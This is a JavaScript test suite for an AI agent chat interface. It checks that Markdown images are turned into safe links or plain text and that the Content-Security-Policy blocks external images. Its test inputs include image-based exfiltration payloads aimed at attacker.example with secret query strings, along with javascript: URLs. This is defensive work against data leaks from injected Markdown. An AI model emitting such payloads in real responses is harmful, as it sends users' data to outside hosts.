const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('node:path');
const Module = require('node:module');
const React = require('react');
const { renderToStaticMarkup } = require('react-dom/server');
const { registerTsLoader } = require('./helpers/register-ts-loader.cjs');
const { installDomTestEnvironment } = require('./helpers/dom-test-environment.cjs');
const { cleanupReactDomTestEnvironment } = require('./helpers/react-dom-teardown.cjs');

const restoreDom = installDomTestEnvironment();
global.IS_REACT_ACT_ENVIRONMENT = true;
const { cleanup } = require('@testing-library/react');

registerTsLoader({ jsx: true });
require.extensions['.tsx'] = require.extensions['.ts'];

const root = path.resolve(__dirname, '..');
const originalLoad = Module._load;
const originalNodeEnv = process.env.NODE_ENV;

let ReactMarkdownComponent;
let AgentMessageList;
let MessageBubble;
const capturedComponents = [];

function deleteIfCached(relativePath) {
  try {
    const resolved = require.resolve(path.join(root, relativePath));
    delete require.cache[resolved];
  } catch {
    // Module not cached.
  }
}

test.before(async () => {
  const reactMarkdown = await import('react-markdown');
  const remarkGfm = await import('remark-gfm');
  ReactMarkdownComponent = reactMarkdown.default;

  const esm = {
    'react-markdown': {
      ...reactMarkdown,
      default: props => {
        if (props.components) capturedComponents.push(props.components);
        return React.createElement(reactMarkdown.default, props);
      },
    },
    'remark-gfm': remarkGfm,
  };

  Module._load = function loadWithMocks(request, parent, isMain) {
    if (esm[request]) return { __esModule: true, ...esm[request] };
    if (request === '@/lib/i18n-context') return { useTranslation: () => ({ t: key => key }) };
    if (request === '@/components/ui/Toast') return { useToast: () => ({ showToast: () => {} }) };
    if (request === '@/components/ui/icons') return new Proxy({}, { get: () => () => null });
    if (request === './ProposalCard' || request === './AgentMemoryNote') {
      return { __esModule: true, default: () => null };
    }
    if (request === './AgentContextMeter') {
      return { formatTokenCount: count => String(count) };
    }
    if (request.startsWith('@/components/chat/') && !request.endsWith('MessageMarkdown')) {
      return { __esModule: true, default: () => null };
    }
    return originalLoad.call(this, request, parent, isMain);
  };

  try {
    deleteIfCached('src/components/agent/AgentMessageList.tsx');
    deleteIfCached('src/components/chat/MessageBubble.tsx');
    AgentMessageList = require('../src/components/agent/AgentMessageList.tsx').default;
    MessageBubble = require('../src/components/chat/MessageBubble.tsx').default;
  } finally {
    Module._load = originalLoad;
  }
});

test.afterEach(() => {
  cleanup();
  capturedComponents.length = 0;
  if (originalNodeEnv === undefined) delete process.env.NODE_ENV;
  else process.env.NODE_ENV = originalNodeEnv;
  deleteIfCached('next.config.ts');
});

test.after(async () => {
  await cleanupReactDomTestEnvironment(restoreDom);
});

function renderAgentMarkdown(content, { live = false } = {}) {
  const props = live
    ? {
      messages: [],
      live: {
        userContent: 'hi',
        segments: [{ kind: 'text', text: content }],
        error: null,
      },
      emptyState: null,
    }
    : {
      messages: [
        {
          id: 1,
          role: 'assistant',
          content,
          tool_calls: null,
          tool_call_id: null,
          tool_name: null,
          tool_ok: null,
          event: null,
          created_at: '',
        },
      ],
      live: null,
      emptyState: null,
    };
  return renderToStaticMarkup(React.createElement(AgentMessageList, props));
}

function renderSummaryMarkdown(content) {
  return renderToStaticMarkup(React.createElement(MessageBubble, {
    message: {
      id: 'sum-1',
      conversation_id: 'c1',
      role: 'assistant',
      content,
      token_count: 1,
      created_at: '',
      metadata: { isSummary: true },
    },
    characterName: 'Alice',
    avatarUrl: null,
  }));
}

function parseDom(html) {
  const container = document.createElement('div');
  container.innerHTML = html;
  return container;
}

for (const [surface, renderFn] of [
  ['AgentMessageList history', content => renderAgentMarkdown(content, { live: false })],
  ['AgentMessageList live', content => renderAgentMarkdown(content, { live: true })],
  ['SummaryCard', content => renderSummaryMarkdown(content)],
]) {
  test(`${surface} converts web Markdown images into safe external links with zero img tags`, () => {
    const cases = [
      ['![alt](https://attacker.example/leak?q=secret)', 'https://attacker.example/leak?q=secret', 'alt'],
      ['![alt](http://attacker.example/leak)', 'http://attacker.example/leak', 'alt'],
      ['![contact](mailto:leak@attacker.example)', 'mailto:leak@attacker.example', 'contact'],
      ['![](https://attacker.example/no-alt.png)', 'https://attacker.example/no-alt.png', 'https://attacker.example/no-alt.png'],
      ['![ref alt][imgref]\n\n[imgref]: https://attacker.example/ref?q=secret', 'https://attacker.example/ref?q=secret', 'ref alt'],
    ];

    for (const [md, expectedHref, expectedText] of cases) {
      const dom = parseDom(renderFn(md));
      assert.equal(dom.querySelectorAll('img').length, 0, `${surface} must render zero img tags for ${md}`);
      const links = dom.querySelectorAll('a');
      assert.equal(links.length, 1, `${surface} should render one anchor for ${md}`);
      assert.equal(links[0].getAttribute('href'), expectedHref);
      assert.equal(links[0].getAttribute('target'), '_blank');
      assert.equal(links[0].getAttribute('rel'), 'noopener noreferrer');
      assert.equal(links[0].textContent, expectedText);
    }

    // Image nested inside a link must not produce nested <a> elements
    const nested = parseDom(renderFn('[![alt](https://attacker.example/img.png)](https://safe.example/)'));
    assert.equal(nested.querySelectorAll('img').length, 0);
    const nestedLinks = nested.querySelectorAll('a');
    assert.equal(nestedLinks.length, 1);
    assert.equal(nestedLinks[0].getAttribute('href'), 'https://safe.example/');
    assert.equal(nestedLinks[0].textContent, 'alt');
  });

  test(`${surface} renders non-web Markdown image syntax as plain text with zero img tags`, () => {
    for (const md of [
      '![alt](javascript:alert(1))',
      '![alt](/local)',
      '![alt](data:image/png;base64,AAAA)',
      '![alt][badref]\n\n[badref]: javascript:alert(1)',
    ]) {
      const dom = parseDom(renderFn(md));
      assert.equal(dom.querySelectorAll('img').length, 0, `${surface} must render zero img tags for ${md}`);
      assert.equal(dom.querySelectorAll('a').length, 0, `${surface} must render zero links for ${md}`);
      assert.ok(dom.textContent.includes('alt'), `${surface} should keep plain text for ${md}`);
    }
  });

  test(`${surface} preserves headings, lists, tables, blockquotes, links, and code blocks`, () => {
    const md = [
      '# Heading 1',
      '',
      '- item one',
      '- item two',
      '',
      '> quoted text',
      '',
      '[safe link](https://example.com)',
      '',
      '| Col A | Col B |',
      '| --- | --- |',
      '| 1 | 2 |',
      '',
      '```ts',
      'const x = 1;',
      '```',
    ].join('\n');

    const dom = parseDom(renderFn(md));
    assert.equal(dom.querySelector('h1')?.textContent, 'Heading 1');
    assert.equal(dom.querySelectorAll('ul li').length, 2);
    assert.equal(dom.querySelector('blockquote')?.textContent.trim(), 'quoted text');
    const link = dom.querySelector('a');
    assert.equal(link?.getAttribute('href'), 'https://example.com');
    assert.equal(link?.getAttribute('target'), '_blank');
    assert.equal(link?.getAttribute('rel'), 'noopener noreferrer');
    assert.equal(dom.querySelectorAll('table td').length, 2);
    assert.ok(dom.querySelector('pre code')?.textContent.includes('const x = 1;'));
  });
}

test('defensive img component overrides block img elements even if remarkSafeImages is bypassed', () => {
  renderAgentMarkdown('hello');
  renderSummaryMarkdown('hello');
  assert.equal(capturedComponents.length, 2);

  for (const components of capturedComponents) {
    assert.equal(typeof components.img, 'function', 'components map must define a defensive img override');

    // Render directly with no remark plugins so ReactMarkdown invokes components.img
    const webHtml = renderToStaticMarkup(React.createElement(ReactMarkdownComponent, {
      components,
      children: '![alt](https://attacker.example/bypass?q=1)',
    }));
    const webDom = parseDom(webHtml);
    assert.equal(webDom.querySelectorAll('img').length, 0);
    const link = webDom.querySelector('a');
    assert.ok(link);
    assert.equal(link.getAttribute('href'), 'https://attacker.example/bypass?q=1');
    assert.equal(link.getAttribute('target'), '_blank');
    assert.equal(link.getAttribute('rel'), 'noopener noreferrer');
    assert.equal(link.textContent, 'alt');

    const nonWebHtml = renderToStaticMarkup(React.createElement(ReactMarkdownComponent, {
      components,
      children: '![local alt](/local/file.png)',
    }));
    const nonWebDom = parseDom(nonWebHtml);
    assert.equal(nonWebDom.querySelectorAll('img').length, 0);
    assert.equal(nonWebDom.querySelectorAll('a').length, 0);
    assert.ok(nonWebDom.textContent.includes('local alt'));
  }
});

test('next.config.ts sets CSP img-src to self, data:, and blob: without https:', async () => {
  for (const env of ['production', 'development']) {
    process.env.NODE_ENV = env;
    deleteIfCached('next.config.ts');
    const config = require('../next.config.ts').default;
    const headers = await config.headers();
    const csp = headers[0].headers.find(header => header.key === 'Content-Security-Policy')?.value;
    assert.ok(csp, `CSP header must exist in ${env}`);

    const directives = csp.split(';').map(part => part.trim());
    const imgSrc = directives.find(part => part.startsWith('img-src '));
    const connectSrc = directives.find(part => part.startsWith('connect-src '));

    assert.equal(imgSrc, "img-src 'self' data: blob:", `img-src must be tightened in ${env}`);
    assert.doesNotMatch(imgSrc, /\bhttps?:/, `img-src must not allow arbitrary https: in ${env}`);
    assert.equal(
      connectSrc,
      env === 'production' ? "connect-src 'self'" : "connect-src 'self' ws:",
      `connect-src must remain unchanged in ${env}`,
    );
  }
});
